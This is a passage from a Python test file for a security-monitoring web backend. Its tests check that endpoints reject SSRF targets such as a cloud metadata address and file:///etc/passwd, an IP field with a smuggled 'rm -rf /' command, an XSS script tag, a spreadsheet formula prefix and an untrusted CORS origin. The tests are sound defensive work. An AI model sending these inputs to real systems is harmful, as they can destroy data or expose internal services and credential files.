        db.refresh(row)
        inserted_id = row.id

    async def _run():
        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://testserver") as client:
            # 1. SSRF metadata & scheme blocking
            ssrf1 = await client.post(
                "/api/website-scan/analyze",
                json={"target_url": "http://169.254.169.254/latest/meta-data/"},
            )
            assert ssrf1.status_code == 400

            ssrf2 = await client.post(
                "/api/scanner/audit",
                json={"target_url": "http://169.254.169.254/latest/meta-data/"},
            )
            assert ssrf2.status_code == 400

            ssrf3 = await client.post(
                "/api/tools/auth-shield/website",
                json={"target_url": "file:///etc/passwd"},
            )
            assert ssrf3.status_code == 400

            wh_ssrf = await client.post(
                "/api/notifications/config",
                json={"webhook_url": "http://127.0.0.1:8000/api/overview", "enabled": True},
            )
            assert wh_ssrf.status_code == 400

            # 2. Invalid IP rejected at connection quarantine endpoint
            bad_q = await client.post(
                "/api/tools/connections/quarantine",
                json={"remote_ip": "not-an-ip;rm -rf /"},
            )
            assert bad_q.status_code == 400

            # 3. HTML report escapes XSS tags & CSV escapes formula prefixes
            html_rep = await client.get("/api/reports/incident-summary")
            assert html_rep.status_code == 200
            assert "<script>alert('xss_test')</script>" not in html_rep.text
            assert "&lt;script&gt;alert(&#x27;xss_test&#x27;)&lt;/script&gt;" in html_rep.text
            assert html_rep.headers.get("x-content-type-options") == "nosniff"
            assert html_rep.headers.get("referrer-policy") == "strict-origin-when-cross-origin"

            csv_rep = await client.get("/api/threats/alerts/export/csv")
            assert csv_rep.status_code == 200
            assert "'=IMPORTXML" in csv_rep.text

            # 4. Strict CORS: arbitrary untrusted origin is not echoed with credentials
            cors_res = await client.get("/api/settings", headers={"Origin": "https://evil.example.com"})
            assert cors_res.status_code == 200
            assert cors_res.headers.get("access-control-allow-origin") != "https://evil.example.com"
            assert cors_res.headers.get("access-control-allow-credentials") != "true"
            assert "ai_auto_resolve" in cors_res.json()

            # 5. Settings threshold bounds enforced
            bad_set = await client.post("/api/settings", json={"ml_alert_confidence_threshold": 5.0})
            assert bad_set.status_code == 400

            # 6. Security events endpoint returns array & system status does not leak raw host OS paths
            sec_ev = await client.get("/api/security-events?limit=5")
            assert sec_ev.status_code == 200
            assert isinstance(sec_ev.json(), list)

            sys_st = await client.get("/api/system/status")
            assert sys_st.status_code == 200
            assert sys_st.json()["backend"]["database_url"] == "sqlite:///backend/data/soc_ids.db"

    try:
        asyncio.run(_run())
    finally:
        if inserted_id is not None:
            with SessionLocal() as db:
                db.query(ThreatAlert).filter(ThreatAlert.id == inserted_id).delete()
                db.commit()


